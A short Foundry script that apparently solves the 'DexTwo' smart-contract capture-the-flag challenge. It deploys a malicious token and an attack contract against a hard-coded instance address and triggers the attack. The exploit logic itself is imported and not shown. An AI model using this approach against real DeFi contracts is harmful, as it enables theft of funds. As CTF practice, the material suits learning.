//SPDX-License-Identifier: MIT

pragma solidity ^0.8.0;

import {Script} from "forge-std/Script.sol";
import {DexTwo, SwappableTokenTwo} from "../src/Dex2.sol";
import {AttackDex2} from "../src/AttackDex2.sol";
import {MaliciouseToken} from "../src/MaliciouseToken.sol";

contract AttackDex2Script is Script {
    address constant INSTANCE = 0x6D3eBA3174398eA12aF00c0aa26b323e79713893;

    function run() public {
        vm.startBroadcast();
        DexTwo dex2 = DexTwo(INSTANCE);

        SwappableTokenTwo token1 = SwappableTokenTwo(dex2.token1());
        SwappableTokenTwo token2 = SwappableTokenTwo(dex2.token2());
        MaliciouseToken _mtoken = new MaliciouseToken();
        AttackDex2 _attackDex2 = new AttackDex2(token1, token2, dex2, _mtoken);
        _attackDex2.attack();
        vm.stopBroadcast();
    }
}
